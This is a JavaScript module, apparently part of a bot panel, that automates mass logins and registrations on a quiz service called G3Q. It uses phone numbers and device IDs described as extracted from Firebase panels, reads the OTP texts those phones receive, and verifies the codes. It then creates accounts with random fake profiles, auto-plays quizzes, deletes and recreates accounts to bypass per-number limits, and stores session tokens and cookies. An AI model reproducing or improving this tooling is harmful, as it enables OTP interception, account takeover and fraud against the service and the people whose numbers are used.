'use strict';

const crypto = require('crypto');
const { cleanIndianPhone, getLastMsgKey, waitForOtp } = require('./firebasePanel');
const { runAutoQuiz } = require('./quizRunner');
const { generateRandomProfile } = require('./randomProfile');
const { maskMobile } = require('./g3qClient');

function createFirebaseAutoEngine({ g3qClient, storage, panelStore, onAccountReady = null }) {
  const runs = new Map();
  let activeRunId = null;

  function cleanupOldRuns() {
    const cutoff = Date.now() - 2 * 60 * 60 * 1000;
    for (const [id, run] of runs.entries()) {
      if (run.finishedAt && run.finishedAt < cutoff && id !== activeRunId) {
        runs.delete(id);
      }
    }
  }

  function getRunState(runId = null) {
    const id = runId || activeRunId;
    if (!id) return null;
    const r = runs.get(id);
    if (!r) return null;
    return {
      runId: r.runId,
      status: r.status,
      startedAt: r.startedAt,
      finishedAt: r.finishedAt,
      config: r.config,
      stats: { ...r.stats },
      workers: r.workers,
      logs: r.logs.slice(-120),
    };
  }

  function pushEvent(run, type, payload) {
    const ev = { ts: Date.now(), type, ...payload };
    for (const listener of run.listeners) {
      try {
        listener(ev);
      } catch {
        // Ignore closed SSE listener
      }
    }
  }

  function addLog(run, level, message, phone = null) {
    const entry = {
      ts: Date.now(),
      level,
      phone: phone ? maskMobile(phone) : null,
      message,
    };
    run.logs.push(entry);
    if (run.logs.length > 300) {
      run.logs.shift();
    }
    pushEvent(run, 'log', entry);
  }

  function stopRun(runId = null) {
    const id = runId || activeRunId;
    const run = id ? runs.get(id) : null;
    if (!run || run.status !== 'running') return false;
    run.status = 'stopping';
    run.controller.abort();
    addLog(run, 'warn', 'Stop requested by user — aborting active workers...');
    pushEvent(run, 'state', { status: run.status, stats: run.stats });
    return true;
  }

  async function resolveRandomSignupProfile(role) {
    return await generateRandomProfile({ g3qClient, role });
  }

  async function requestOtpWithCooldownWait(phone, onWait, signal) {
    try {
      return await g3qClient.requestOtp(phone);
    } catch (err) {
      const waitFromField = Number(err.data?.resendSeconds) || 0;
      const waitFromMsg = Number(String(err.message || '').match(/(\d+)\s*(?:s|sec|second)/i)?.[1] || 0);
      const isCooldown =
        waitFromField > 0 ||
        err.status === 429 ||
        /(?:wait|cooldown|resend|too\s*many|try\s*again)/i.test(String(err.message || ''));

      if (!isCooldown || signal?.aborted) throw err;

      const waitSec = Math.min(Math.max(waitFromField || waitFromMsg || 15, 1), 60);
      if (typeof onWait === 'function') onWait(waitSec);
      await waitAbortable(waitSec * 1000, signal);
      if (signal?.aborted) throw err;
      return await g3qClient.requestOtp(phone);
    }
  }

  async function waitAbortable(ms, signal) {
    if (ms <= 0 || signal?.aborted) return;
    await new Promise((resolve) => {
      const timer = setTimeout(() => {
        signal?.removeEventListener('abort', onAbort);
        resolve();
      }, ms);
      const onAbort = () => {
        clearTimeout(timer);
        resolve();
      };
      signal?.addEventListener('abort', onAbort, { once: true });
    });
  }

  const MAX_WORKERS = 50;
  const DEFAULT_WORKERS = 25;

  function startRun({
    devices = [],
    concurrency = DEFAULT_WORKERS,
    targetSuccess = 0,
    otpTimeoutSec = 30,
    signupRole = 'citizen',
    quizMode = 'fast', // 'fast' | 'safe50s' | 'none'
    language = 'en',
    autoDeleteAfter = false,
    cyclesPerNumber = null,
    ignoreUsed = false,
    saveSession = false,
    saveExistingDirectly = false,
  } = {}) {
    if (activeRunId) {
      const current = runs.get(activeRunId);
      if (current && current.status === 'running') {
        const err = new Error('A Firebase Auto-Engine run is already in progress. Stop it first.');
        err.status = 409;
        throw err;
      }
    }

    if (!Array.isArray(devices) || devices.length === 0) {
      const err = new Error('No extracted Firebase devices/numbers provided.');
      err.status = 400;
      throw err;
    }

    cleanupOldRuns();
    const runId = crypto.randomUUID();
    const clampedConcurrency = Math.min(Math.max(1, Number(concurrency) || DEFAULT_WORKERS), MAX_WORKERS, devices.length);
    const otpTimeoutMs = Math.min(Math.max(5, Number(otpTimeoutSec) || 30), 120) * 1000;
    const resolvedAutoDelete = Boolean(autoDeleteAfter);
    const rawCycles = Number(cyclesPerNumber);
    const resolvedCycles = Number.isFinite(rawCycles) && rawCycles >= 1
      ? Math.min(Math.max(1, Math.trunc(rawCycles)), 4)
      : (resolvedAutoDelete ? 3 : 1);
    const resolvedSaveSession = Boolean(saveSession || quizMode === 'none');
    const goal = Number(targetSuccess) > 0 ? Number(targetSuccess) : devices.length;

    const run = {
      runId,
      status: 'running',
      startedAt: Date.now(),
      finishedAt: null,
      controller: new AbortController(),
      listeners: new Set(),
      logs: [],
      config: {
        totalDevices: devices.length,
        concurrency: clampedConcurrency,
        targetSuccess: goal,
        otpTimeoutSec: otpTimeoutMs / 1000,
        signupRole,
        quizMode,
        language,
        autoDeleteAfter: resolvedAutoDelete || resolvedCycles > 1,
        cyclesPerNumber: resolvedCycles,
        ignoreUsed: Boolean(ignoreUsed),
        saveSession: resolvedSaveSession,
        saveExistingDirectly: Boolean(saveExistingDirectly),
      },
      stats: {
        total: devices.length,
        processed: 0,
        success: 0,
        cyclesCompleted: 0,
        sessionsSaved: 0,
        registered: 0,
        loggedIn: 0,
        quizCompleted: 0,
        deleted: 0,
        alreadyPlayed: 0,
        otpTimeout: 0,
        failed: 0,
        skipped: 0,
      },
      workers: Array.from({ length: clampedConcurrency }, (_, idx) => ({
        workerId: idx + 1,
        phone: null,
        step: 'idle',
        message: 'Waiting...',
      })),
    };

    runs.set(runId, run);
    activeRunId = runId;

    executeRun(run, devices, {
      clampedConcurrency,
      goal,
      otpTimeoutMs,
      signupRole,
      quizMode,
      language,
      autoDeleteAfter: resolvedAutoDelete || resolvedCycles > 1,
      cyclesPerNumber: resolvedCycles,
      ignoreUsed: Boolean(ignoreUsed),
      saveSession: resolvedSaveSession,
      saveExistingDirectly: Boolean(saveExistingDirectly),
    });

    return getRunState(runId);
  }

  async function executeRun(run, devices, opts) {
    const usedNumbers = opts.ignoreUsed ? new Set() : await panelStore.loadUsedNumbers();
    const inFlightPhones = new Set();
    let cursor = 0;

    const updateWorker = (workerIdx, patch) => {
      run.workers[workerIdx] = { ...run.workers[workerIdx], ...patch };
      pushEvent(run, 'worker', { worker: run.workers[workerIdx], stats: run.stats });
    };

    const runWorker = async (workerIdx) => {
      while (cursor < devices.length) {
        if (run.controller.signal.aborted) break;
        if (run.stats.success >= opts.goal) break;

        const item = devices[cursor++];
        const phone = cleanIndianPhone(item?.phone);
        const deviceId = String(item?.clientId || item?.deviceId || '').trim();
        const panelUrl = String(item?.panelUrl || '').trim();

        if (!phone || !deviceId || !panelUrl) {
          run.stats.processed += 1;
          run.stats.skipped += 1;
          continue;
        }

        if (usedNumbers.has(phone) || inFlightPhones.has(phone)) {
          run.stats.processed += 1;
          run.stats.skipped += 1;
          addLog(run, 'dim', `Skipped ${maskMobile(phone)} (already used)`, phone);
          pushEvent(run, 'stats', { stats: run.stats });
          continue;
        }
        inFlightPhones.add(phone);

        const masked = maskMobile(phone);
        const cyclesTarget = Math.min(Math.max(1, Number(opts.cyclesPerNumber) || 1), 4);
        const deleteAndRecord = async (tok, uid, msgText) => {
          updateWorker(workerIdx, { phone: masked, step: 'delete', message: msgText || 'Deleting G3Q account...' });
          const delRes = await g3qClient.deleteAccount(tok, { consentAccepted: true, verifyFirst: false });
          if (typeof storage.removeAccount === 'function') {
            await storage.removeAccount({ token: tok, id: uid }).catch(() => false);
          }
          let usageAfter = null;
          if (!delRes?.alreadyGone && typeof storage.recordNumberDelete === 'function') {
            usageAfter = await storage.recordNumberDelete(phone).catch(() => null);
          } else if (typeof storage.getNumberUsage === 'function') {
            usageAfter = await storage.getNumberUsage(phone).catch(() => null);
          }
          run.stats.deleted += 1;
          return { delRes, usageAfter };
        };

        let anyOtpRequested = false;
        let anyCycleSucceeded = false;
        let savedExistingDirectly = false;

        try {
          const initialUsage = typeof storage.getNumberUsage === 'function'
            ? await storage.getNumberUsage(phone).catch(() => null)
            : null;
          if (initialUsage?.limitReached && opts.autoDeleteAfter && cyclesTarget <= 3 && !opts.saveExistingDirectly) {
            run.stats.processed += 1;
            run.stats.skipped += 1;
            addLog(run, 'warn', `Skipped ${masked} (max 3/3 deletes reached)`, phone);
            continue;
          }

          let completedPlays = 0;
          let cleanupAttempts = 0;
          let accountFreed = false;
          const consumedMsgKeys = new Set();

          while (completedPlays < cyclesTarget) {
            if (run.controller.signal.aborted) break;
            if (opts.targetSuccess > 0 && run.stats.success >= opts.goal) break;

            const usageNow = typeof storage.getNumberUsage === 'function'
              ? await storage.getNumberUsage(phone).catch(() => null)
              : null;
            if (usageNow?.limitReached && opts.autoDeleteAfter && cyclesTarget <= 3 && completedPlays > 0 && !accountFreed) {
              break;
            }

            const cycleLabel = cyclesTarget > 1 ? `[${completedPlays + 1}/${cyclesTarget}] ` : '';
            let cycleOtpRequested = false;

            try {
              updateWorker(workerIdx, { phone: masked, step: 'snapshot', message: `${cycleLabel}Snapshotting Firebase SMS...` });
              const snap = await getLastMsgKey(panelUrl, deviceId);

              if (run.controller.signal.aborted) break;

              updateWorker(workerIdx, { phone: masked, step: 'request_otp', message: `${cycleLabel}Requesting G3Q OTP...` });
              const otpReq = await requestOtpWithCooldownWait(
                phone,
                (waitSec) => {
                  addLog(run, 'info', `${cycleLabel}OTP cooldown for ${masked} — waiting ${waitSec}s...`, phone);
                  updateWorker(workerIdx, { phone: masked, step: 'cooldown', message: `${cycleLabel}OTP cooldown (${waitSec}s)...` });
                },
                run.controller.signal
              );
              const otpToken = otpReq?.otpToken || otpReq?.otp_token;
              const device = otpReq?.device || null;
              if (!otpToken) {
                throw new Error(otpReq?.message || 'No otp_token returned by G3Q');
              }
              anyOtpRequested = true;
              cycleOtpRequested = true;
              addLog(run, 'info', `${cycleLabel}OTP requested for ${masked} — watching Firebase`, phone);

              const otpDeadline = Date.now() + opts.otpTimeoutMs;
              const excludeOtps = new Set();
              const excludeKeys = new Set(consumedMsgKeys);
              let verifyRes = null;

              while (Date.now() < otpDeadline) {
                if (run.controller.signal.aborted) break;
                const remainingMs = Math.max(2000, otpDeadline - Date.now());
                updateWorker(workerIdx, {
                  phone: masked,
                  step: 'wait_otp',
                  message: `${cycleLabel}Watching Firebase (${Math.ceil(remainingMs / 1000)}s)...`,
                });

                const otpPollIntervalMs = opts.clampedConcurrency > 25 ? 800 : opts.clampedConcurrency > 12 ? 600 : 400;
                const otpResult = await waitForOtp(panelUrl, deviceId, snap.lastKey, {
                  activeSubpath: snap.activeSubpath,
                  seenKeys: snap.seenKeys,
                  matchedSubpaths: snap.matchedSubpaths,
                  seenBySubpath: snap.seenBySubpath,
                  lastKeyBySubpath: snap.lastKeyBySubpath,
                  excludeOtps,
                  excludeKeys,
                  timeoutMs: remainingMs,
                  pollIntervalMs: otpPollIntervalMs,
                  signal: run.controller.signal,
                });

                if (!otpResult || !otpResult.otp) {
                  break;
                }

                const compositeKey = otpResult.key
                  ? `${otpResult.subpath || snap.activeSubpath || 'messages'}:${otpResult.key}`
                  : null;
                addLog(run, 'ok', `${cycleLabel}OTP grabbed for ${masked}: ${otpResult.otp}`, phone);
                updateWorker(workerIdx, { phone: masked, step: 'verify_otp', message: `${cycleLabel}Verifying OTP ${otpResult.otp}...` });

                try {
                  verifyRes = await g3qClient.verifyOtp({
                    otpToken,
                    otp: otpResult.otp,
                    device,
                  });
                  if (compositeKey) consumedMsgKeys.add(compositeKey);
                  break;
                } catch (verErr) {
                  const isWrongOtp = verErr.status && verErr.status >= 400 && verErr.status < 500;
                  if (!isWrongOtp || Date.now() + 1500 >= otpDeadline || run.controller.signal.aborted) {
                    throw verErr;
                  }
                  excludeOtps.add(otpResult.otp);
                  if (compositeKey) {
                    excludeKeys.add(compositeKey);
                    consumedMsgKeys.add(compositeKey);
                  }
                  addLog(run, 'warn', `${cycleLabel}Ignored non-matching SMS OTP for ${masked}; waiting for next SMS...`, phone);
                }
              }

              if (run.controller.signal.aborted) break;
              if (!verifyRes) {
                if (!anyCycleSucceeded) {
                  run.stats.otpTimeout += 1;
                  run.stats.failed += 1;
                  run.stats.processed += 1;
                  await panelStore.markUsed(phone);
                  usedNumbers.add(phone);
                }
                addLog(run, 'warn', `${cycleLabel}OTP timeout for ${masked}`, phone);
                updateWorker(workerIdx, { phone: masked, step: 'timeout', message: `${cycleLabel}OTP Timeout` });
                break;
              }

              let finalToken = verifyRes?.token || null;
              let finalUser = verifyRes?.user || null;
              let regRes = null;
              const isExistingAccount = !(verifyRes?.needsSignup && !finalToken);

              if (verifyRes?.needsSignup && !finalToken) {
                updateWorker(workerIdx, { phone: masked, step: 'signup', message: `${cycleLabel}Auto-registering (${opts.signupRole})...` });
                const profile = await resolveRandomSignupProfile(opts.signupRole);
                const signupOtpToken = verifyRes.otpToken || verifyRes.otp_token || otpToken;

                if (profile.role === 'college' || profile.role === 'student') {
                  regRes = await g3qClient.registerRoster({
                    otpToken: signupOtpToken,
                    role: profile.role,
                    fullName: profile.fullName,
                    dateOfBirth: profile.dateOfBirth,
                    gender: profile.gender,
                    grade: profile.grade,
                    districtId: profile.districtId,
                    talukaId: profile.talukaId,
                    instituteId: profile.instituteId,
                    device,
                  });
                } else {
                  regRes = await g3qClient.registerCitizen({
                    otpToken: signupOtpToken,
                    name: profile.name,
                    surname: profile.surname,
                    dateOfBirth: profile.dateOfBirth,
                    gender: profile.gender,
                    districtId: profile.districtId,
                    talukaId: profile.talukaId,
                    device,
                  });
                }

                finalToken = regRes?.token;
                finalUser = regRes?.user || { name: profile.fullName, role: profile.role };
                if (!finalToken) {
                  throw new Error(regRes?.message || 'Registration completed without token');
                }
                run.stats.registered += 1;
                addLog(run, 'ok', `${cycleLabel}Registered ${profile.fullName} (${masked})`, phone);
              } else {
                if (!finalUser && finalToken) {
                  finalUser = await g3qClient.getMe(finalToken).catch(() => null);
                }
                run.stats.loggedIn += 1;
                addLog(run, 'ok', `${cycleLabel}Logged in existing account ${masked}`, phone);
              }

              if (!finalToken) {
                throw new Error('Authentication completed without token');
              }
              accountFreed = false;

              g3qClient.enrollDevice(finalToken, device).catch(() => {});

              const saveExistingDirect = Boolean(opts.saveExistingDirectly && isExistingAccount);
              const wantDeleteAfter = !saveExistingDirect && ((completedPlays + 1 < cyclesTarget) || Boolean(opts.autoDeleteAfter));
              const canDeleteNow = !usageNow?.limitReached;
              const authCookies = Array.isArray(verifyRes?.setCookies) && verifyRes.setCookies.length > 0
                ? verifyRes.setCookies
                : (Array.isArray(regRes?.setCookies) ? regRes.setCookies : []);

              const shouldPersistNow = Boolean(
                saveExistingDirect ||
                (opts.saveSession && !wantDeleteAfter) ||
                (isExistingAccount && (!wantDeleteAfter || !canDeleteNow))
              );

              let savedAcc = null;
              if (typeof onAccountReady === 'function') {
                savedAcc = await onAccountReady({
                  token: finalToken,
                  user: finalUser,
                  mobile: phone,
                  cookies: authCookies,
                  device,
                  source: saveExistingDirect
                    ? 'firebase_existing_saved'
                    : opts.quizMode === 'none'
                    ? 'firebase_login_only'
                    : 'firebase_auto',
                  forcePersist: shouldPersistNow,
                }).catch(() => null);
              }

              if (saveExistingDirect) {
                savedExistingDirectly = true;
                completedPlays = cyclesTarget;
                anyCycleSucceeded = true;
                run.stats.cyclesCompleted += 1;
                run.stats.sessionsSaved += 1;
                addLog(
                  run,
                  'ok',
                  `${cycleLabel}Existing account (${masked} — ${finalUser?.name || 'Candidate'}): session saved directly`,
                  phone
                );
                updateWorker(workerIdx, {
                  phone: masked,
                  step: 'saved',
                  message: 'Existing session saved ✓',
                });
                pushEvent(run, 'account_saved', {
                  stats: run.stats,
                  phone: masked,
                  name: finalUser?.name || 'Candidate',
                  savedToDisk: Boolean(savedAcc?.savedToDisk),
                });
                pushEvent(run, 'stats', { stats: run.stats });
                break;
              }

              if (opts.quizMode !== 'none') {
                updateWorker(workerIdx, { phone: masked, step: 'quiz', message: `${cycleLabel}Running quiz (${opts.quizMode})...` });
                const quizRes = await runAutoQuiz({
                  client: g3qClient,
                  storage,
                  token: finalToken,
                  user: finalUser,
                  mobile: phone,
                  language: opts.language,
                  pacingMode: opts.quizMode === 'safe50s' ? 'safe50s' : 'fast',
                  perQuestionDelayMs: opts.quizMode === 'fast' ? 250 : null,
                  autoDeleteAfter: wantDeleteAfter && canDeleteNow,
                  signal: run.controller.signal,
                  onEvent: (ev) => {
                    if (ev.type === 'question_saved') {
                      updateWorker(workerIdx, {
                        phone: masked,
                        step: 'quiz',
                        message: `${cycleLabel}Quiz Q${ev.order ?? ev.index ?? '?'}/${ev.total} saved`,
                      });
                    }
                  },
                });

                if (quizRes?.alreadyPlayed) {
                  run.stats.alreadyPlayed += 1;
                  addLog(run, 'warn', `${cycleLabel}${masked} already played this week`, phone);
                  if (wantDeleteAfter && canDeleteNow && cleanupAttempts < 2 && !run.controller.signal.aborted) {
                    cleanupAttempts += 1;
                    const { usageAfter } = await deleteAndRecord(
                      finalToken,
                      finalUser?.id,
                      `${cycleLabel}Deleting already-played account...`
                    );
                    accountFreed = true;
                    addLog(
                      run,
                      'ok',
                      `${cycleLabel}Deleted already-played account (${masked}) [${usageAfter?.deleteCount ?? '?'}/3] — restarting fresh`,
                      phone
                    );
                    await waitAbortable(500, run.controller.signal);
                    continue;
                  }
                  if (typeof onAccountReady === 'function') {
                    const keptAcc = await onAccountReady({
                      token: finalToken,
                      user: finalUser,
                      mobile: phone,
                      cookies: authCookies,
                      device,
                      source: 'firebase_existing_saved',
                      forcePersist: true,
                    }).catch(() => null);
                    run.stats.sessionsSaved += 1;
                    anyCycleSucceeded = true;
                    pushEvent(run, 'account_saved', {
                      stats: run.stats,
                      phone: masked,
                      name: finalUser?.name || 'Candidate',
                      savedToDisk: Boolean(keptAcc?.savedToDisk),
                    });
                  }
                  break;
                }

                completedPlays += 1;
                anyCycleSucceeded = true;
                run.stats.cyclesCompleted += 1;
                run.stats.quizCompleted += 1;
                const rec = quizRes?.sessionRecord || quizRes?.result || {};
                const scoreTxt = rec.correctCount != null
                  ? `${rec.correctCount}/${rec.questionCount || 15}`
                  : `${rec.questions?.length || 15} Qs`;
                addLog(run, 'ok', `${cycleLabel}Quiz saved ${masked}: ${scoreTxt}`, phone);

                if (quizRes?.accountDeleted) {
                  accountFreed = true;
                  run.stats.deleted += 1;
                  addLog(
                    run,
                    'ok',
                    `${cycleLabel}Auto-deleted ${masked} (${quizRes.usage?.deleteCount ?? '?'}/3)`,
                    phone
                  );
                } else if (wantDeleteAfter && canDeleteNow && !quizRes?.deleteResult?.skippedLimit && !run.controller.signal.aborted) {
                  try {
                    const { usageAfter } = await deleteAndRecord(
                      finalToken,
                      finalUser?.id,
                      `${cycleLabel}Retrying auto-delete...`
                    );
                    accountFreed = true;
                    addLog(run, 'ok', `${cycleLabel}Auto-deleted ${masked} (${usageAfter?.deleteCount ?? '?'}/3)`, phone);
                  } catch (delErr) {
                    addLog(run, 'warn', `${cycleLabel}Delete failed for ${masked}: ${delErr.message}`, phone);
                    break;
                  }
                } else if (wantDeleteAfter && !canDeleteNow) {
                  addLog(run, 'info', `${cycleLabel}Kept ${masked} cleanly (3/3 deletes already used)`, phone);
                }
              } else {
                completedPlays += 1;
                anyCycleSucceeded = true;
                run.stats.cyclesCompleted += 1;
                if (wantDeleteAfter && canDeleteNow && !run.controller.signal.aborted) {
                  const { usageAfter } = await deleteAndRecord(
                    finalToken,
                    finalUser?.id,
                    `${cycleLabel}Auto-deleting account...`
                  );
                  accountFreed = true;
                  addLog(run, 'ok', `${cycleLabel}Auto-deleted ${masked} (${usageAfter?.deleteCount ?? '?'}/3)`, phone);
                } else if (wantDeleteAfter && !canDeleteNow) {
                  addLog(run, 'info', `${cycleLabel}Kept ${masked} cleanly (3/3 deletes already used)`, phone);
                } else {
                  run.stats.sessionsSaved += 1;
                  addLog(
                    run,
                    'ok',
                    `${cycleLabel}Session saved for ${masked} (${finalUser?.name || 'Candidate'}) — ready in Accounts`,
                    phone
                  );
                  updateWorker(workerIdx, {
                    phone: masked,
                    step: 'saved',
                    message: 'Session saved cleanly (no quiz)',
                  });
                  pushEvent(run, 'account_saved', {
                    stats: run.stats,
                    phone: masked,
                    name: finalUser?.name || 'Candidate',
                    savedToDisk: Boolean(savedAcc?.savedToDisk),
                  });
                }
              }

              pushEvent(run, 'stats', { stats: run.stats });
              if (completedPlays < cyclesTarget && !run.controller.signal.aborted) {
                const postUsage = typeof storage.getNumberUsage === 'function'
                  ? await storage.getNumberUsage(phone).catch(() => null)
                  : null;
                if (postUsage?.limitReached && opts.autoDeleteAfter && cyclesTarget <= 3 && !accountFreed) {
                  addLog(run, 'info', `${masked} reached 3/3 deletes — stopping replay loop cleanly`, phone);
                  break;
                }
                updateWorker(workerIdx, {
                  phone: masked,
                  step: 'replay_wait',
                  message: `Preparing cycle ${completedPlays + 1}/${cyclesTarget}...`,
                });
                await waitAbortable(500, run.controller.signal);
              }
            } catch (cycleErr) {
              if (run.controller.signal.aborted) break;
              const isInfra = cycleErr.status === 502 || cycleErr.status === 503 || (!cycleOtpRequested && cycleErr.name === 'TimeoutError');
              if (!anyCycleSucceeded) {
                run.stats.failed += 1;
                run.stats.processed += 1;
                if (anyOtpRequested && !isInfra) {
                  await panelStore.markUsed(phone);
                  usedNumbers.add(phone);
                }
              }
              addLog(run, 'err', `${cycleLabel}${masked} error: ${cycleErr.message || 'Unknown error'}`, phone);
              updateWorker(workerIdx, { phone: masked, step: 'error', message: (cycleErr.message || 'Error').slice(0, 60) });
              break;
            }
          }

          if (anyCycleSucceeded) {
            await panelStore.markUsed(phone);
            usedNumbers.add(phone);
            run.stats.success += 1;
            run.stats.processed += 1;
            updateWorker(
              workerIdx,
              {
                phone: masked,
                step: 'done',
                message: savedExistingDirectly
                  ? 'Existing Session Saved ✓'
                  : cyclesTarget > 1
                  ? `Completed ${completedPlays}/${cyclesTarget} cycles!`
                  : (opts.quizMode === 'none' && !opts.autoDeleteAfter ? 'Session Saved ✓' : 'Completed!'),
              }
            );
          }
        } catch (err) {
          if (run.controller.signal.aborted) break;
          if (!anyCycleSucceeded) {
            run.stats.failed += 1;
            run.stats.processed += 1;
          }
          addLog(run, 'err', `${masked} error: ${err.message || 'Unknown error'}`, phone);
          updateWorker(workerIdx, { phone: masked, step: 'error', message: (err.message || 'Error').slice(0, 60) });
        } finally {
          inFlightPhones.delete(phone);
          pushEvent(run, 'stats', { stats: run.stats });
        }
      }

      updateWorker(workerIdx, { phone: null, step: 'idle', message: 'Finished' });
    };

    try {
      await Promise.all(
        Array.from({ length: opts.clampedConcurrency }, (_, idx) => runWorker(idx))
      );
      run.status = run.controller.signal.aborted ? 'stopped' : 'completed';
    } catch (err) {
      run.status = 'failed';
      addLog(run, 'err', `Engine fatal error: ${err.message}`);
    } finally {
      run.finishedAt = Date.now();
      addLog(
        run,
        'info',
        `Run ${run.status.toUpperCase()} — Success: ${run.stats.success}, Saved: ${run.stats.sessionsSaved}, Cycles: ${run.stats.cyclesCompleted}, Quiz: ${run.stats.quizCompleted}, Deleted: ${run.stats.deleted}, Timeout: ${run.stats.otpTimeout}, Failed: ${run.stats.failed}`
      );
      pushEvent(run, 'done', { status: run.status, stats: run.stats, finishedAt: run.finishedAt });
    }
  }

  return {
    runs,
    startRun,
    stopRun,
    getRunState,
  };
}

module.exports = {
  createFirebaseAutoEngine,
};
